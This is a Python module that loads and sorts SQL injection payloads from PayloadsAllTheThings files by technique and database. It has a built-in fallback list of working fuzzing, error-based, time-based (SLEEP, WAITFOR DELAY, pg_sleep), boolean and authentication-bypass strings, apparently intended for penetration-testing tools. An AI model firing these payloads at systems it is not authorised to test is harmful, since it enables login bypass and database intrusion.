#!/usr/bin/env python3
"""
SQLi Payloads Loader - Load payloads from PayloadsAllTheThings files.

Organizes payloads by:
- Technique (error, time, union, boolean, auth bypass, fuzz)
- DBMS (mysql, mssql, oracle, postgresql, sqlite)
"""

import sys
from typing import Dict, List
from dataclasses import dataclass
from pathlib import Path


@dataclass
class PayloadSet:
    """Collection of payloads for a specific purpose."""
    name: str
    payloads: List[str]
    dbms: str = "generic"
    technique: str = "generic"


class PayloadLoader:
    """Load and organize SQL injection payloads."""

    # Base path to PayloadsAllTheThings SQL Injection folder
    PAYLOADS_PATH = Path(__file__).parent / "SQL Injection" / "Intruder"

    # Mapping of files to their purpose
    FILE_MAPPING = {
        # Entry point detection / Fuzzing
        'Generic_Fuzz.txt': ('fuzz', 'generic'),
        'SQL-Injection': ('fuzz', 'generic'),

        # Error-based detection
        'Generic_ErrorBased.txt': ('error', 'generic'),

        # Time-based detection
        'Generic_TimeBased.txt': ('time', 'generic'),
        'FUZZDB_MySQL-WHERE_Time.txt': ('time', 'mysql'),
        'FUZZDB_MSSQL-WHERE_Time.txt': ('time', 'mssql'),

        # Union-based detection
        'Generic_UnionSelect.txt': ('union', 'generic'),

        # Auth bypass
        'Auth_Bypass.txt': ('auth', 'generic'),
        'Auth_Bypass2.txt': ('auth', 'generic'),

        # Polyglots
        'SQLi_Polyglots.txt': ('polyglot', 'generic'),

        # DBMS-specific
        'FUZZDB_MYSQL.txt': ('fuzz', 'mysql'),
        'FUZZDB_MSSQL.txt': ('fuzz', 'mssql'),
        'FUZZDB_Oracle.txt': ('fuzz', 'oracle'),
        'FUZZDB_MSSQL_Enumeration.txt': ('enum', 'mssql'),
        'FUZZDB_Postgres_Enumeration.txt': ('enum', 'postgresql'),
        'FUZZDB_MySQL_ReadLocalFiles.txt': ('file', 'mysql'),

        # Blind injection
        'payloads-sql-blind-MySQL-WHERE': ('boolean', 'mysql'),
        'payloads-sql-blind-MSSQL-WHERE': ('boolean', 'mssql'),
        'payloads-sql-blind-MySQL-INSERT': ('boolean', 'mysql'),
        'payloads-sql-blind-MSSQL-INSERT': ('boolean', 'mssql'),
        'payloads-sql-blind-MySQL-ORDER_BY': ('order', 'mysql'),
    }

    def __init__(self, payloads_path: str = None):
        """Initialize payload loader."""
        if payloads_path:
            self.payloads_path = Path(payloads_path)
        else:
            self.payloads_path = self.PAYLOADS_PATH

        self.payload_sets: Dict[str, PayloadSet] = {}
        self._loaded = False

    def load_all(self) -> Dict[str, PayloadSet]:
        """Load all payloads from files."""
        if self._loaded:
            return self.payload_sets

        if not self.payloads_path.exists():
            print(f"[!] Payloads path not found: {self.payloads_path}", file=sys.stderr)
            self._load_builtin_payloads()
            return self.payload_sets

        for filename, (technique, dbms) in self.FILE_MAPPING.items():
            filepath = self.payloads_path / filename
            if filepath.exists():
                payloads = self._load_file(filepath)
                if payloads:
                    key = f"{technique}_{dbms}"
                    if key in self.payload_sets:
                        self.payload_sets[key].payloads.extend(payloads)
                    else:
                        self.payload_sets[key] = PayloadSet(
                            name=filename,
                            payloads=payloads,
                            dbms=dbms,
                            technique=technique
                        )

        self._loaded = True
        return self.payload_sets

    def _load_file(self, filepath: Path) -> List[str]:
        """Load payloads from a file."""
        payloads = []
        try:
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    line = line.strip()
                    # Skip empty lines and comments
                    if line and not line.startswith('#'):
                        payloads.append(line)
        except Exception as e:
            print(f"[!] Error loading {filepath}: {e}", file=sys.stderr)
        return payloads

    def _load_builtin_payloads(self):
        """Load built-in payloads if files not found."""
        # Fuzzing payloads for entry point detection
        self.payload_sets['fuzz_generic'] = PayloadSet(
            name='builtin_fuzz',
            payloads=[
                "'", "''", '"', '""', '`', '``',
                "1'", '1"', "1`",
                "1 OR 1=1", "' OR '1'='1", '" OR "1"="1',
                "1'--", "1'#", "1'/*",
                "1 AND 1=1", "1 AND 1=2",
                "1' AND '1'='1", "1' AND '1'='2",
                "1/**/OR/**/1=1",
                "1'||'a", "1'+'"
            ],
            dbms='generic',
            technique='fuzz'
        )

        # Error-based payloads
        self.payload_sets['error_generic'] = PayloadSet(
            name='builtin_error',
            payloads=[
                "' AND 1=1--", "' AND 1=2--",
                "' OR 1=1--", "' OR 1=2--",
                "1' ORDER BY 1--", "1' ORDER BY 10--",
                "' HAVING 1=1--", "' GROUP BY 1--",
            ],
            dbms='generic',
            technique='error'
        )

        # Time-based payloads
        self.payload_sets['time_generic'] = PayloadSet(
            name='builtin_time',
            payloads=[
                "' AND SLEEP(5)--", "1 AND SLEEP(5)--",
                "'; WAITFOR DELAY '0:0:5'--",
                "' AND pg_sleep(5)--",
                "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--",
            ],
            dbms='generic',
            technique='time'
        )

        # Boolean payloads
        self.payload_sets['boolean_generic'] = PayloadSet(
            name='builtin_boolean',
            payloads=[
                "' AND 1=1--", "' AND 1=2--",
                "1 AND 1=1", "1 AND 1=2",
                "' AND 'a'='a", "' AND 'a'='b",
            ],
            dbms='generic',
            technique='boolean'
        )

        # Auth bypass payloads
        self.payload_sets['auth_generic'] = PayloadSet(
            name='builtin_auth',
            payloads=[
                "' OR '1'='1", "' OR '1'='1'--", "' OR '1'='1'#",
                "admin'--", "admin'#", "admin'/*",
                "' OR 1=1--", "' OR 1=1#",
                "') OR ('1'='1", "') OR '1'='1'--",
                '" OR "1"="1', '" OR 1=1--',
            ],
            dbms='generic',
            technique='auth'
        )

    def get_payloads(self, technique: str = None, dbms: str = None) -> List[str]:
        """
        Get payloads filtered by technique and/or DBMS.

        Args:
            technique: Filter by technique (fuzz, error, time, union, boolean, auth)
            dbms: Filter by DBMS (mysql, mssql, oracle, postgresql, sqlite, generic)

        Returns:
            List of payloads
        """
        self.load_all()

        payloads = []
        for key, pset in self.payload_sets.items():
            # Apply filters
            if technique and pset.technique != technique:
                continue
            if dbms and pset.dbms != dbms and pset.dbms != 'generic':
                continue

            payloads.extend(pset.payloads)

        return list(set(payloads))  # Deduplicate

    def get_fuzz_payloads(self) -> List[str]:
        """Get payloads for initial fuzzing/entry point detection."""
        return self.get_payloads(technique='fuzz')

    def get_error_payloads(self, dbms: str = None) -> List[str]:
        """Get error-based payloads."""
        return self.get_payloads(technique='error', dbms=dbms)

    def get_time_payloads(self, dbms: str = None) -> List[str]:
        """Get time-based payloads."""
        return self.get_payloads(technique='time', dbms=dbms)

    def get_boolean_payloads(self, dbms: str = None) -> List[str]:
        """Get boolean-based payloads."""
        return self.get_payloads(technique='boolean', dbms=dbms)

    def get_union_payloads(self) -> List[str]:
        """Get UNION-based payloads."""
        return self.get_payloads(technique='union')

    def get_auth_payloads(self) -> List[str]:
        """Get authentication bypass payloads."""
        return self.get_payloads(technique='auth')

    def get_all_detection_payloads(self) -> List[str]:
        """Get all payloads suitable for detection (limited set)."""
        payloads = []

        # Fuzz payloads (entry point)
        payloads.extend(self.get_fuzz_payloads()[:20])

        # Error payloads
        payloads.extend(self.get_error_payloads()[:30])

        # Boolean payloads
        payloads.extend(self.get_boolean_payloads()[:20])

        # Time payloads (limited, slow)
        payloads.extend(self.get_time_payloads()[:10])

        return list(set(payloads))

    def get_stats(self) -> Dict:
        """Get payload statistics."""
        self.load_all()

        stats = {
            'total_payloads': 0,
            'by_technique': {},
            'by_dbms': {}
        }

        for key, pset in self.payload_sets.items():
            count = len(pset.payloads)
            stats['total_payloads'] += count

            if pset.technique not in stats['by_technique']:
                stats['by_technique'][pset.technique] = 0
            stats['by_technique'][pset.technique] += count

            if pset.dbms not in stats['by_dbms']:
                stats['by_dbms'][pset.dbms] = 0
            stats['by_dbms'][pset.dbms] += count

        return stats


# Global loader instance
_loader = None


def get_loader() -> PayloadLoader:
    """Get global payload loader instance."""
    global _loader
    if _loader is None:
        _loader = PayloadLoader()
        _loader.load_all()
    return _loader


if __name__ == '__main__':
    import json

    loader = get_loader()
    stats = loader.get_stats()

    print(json.dumps({
        'payloads_path': str(loader.payloads_path),
        'stats': stats,
        'sample_fuzz': loader.get_fuzz_payloads()[:5],
        'sample_error': loader.get_error_payloads()[:5],
        'sample_time': loader.get_time_payloads()[:5],
        'sample_auth': loader.get_auth_payloads()[:5]
    }, indent=2))
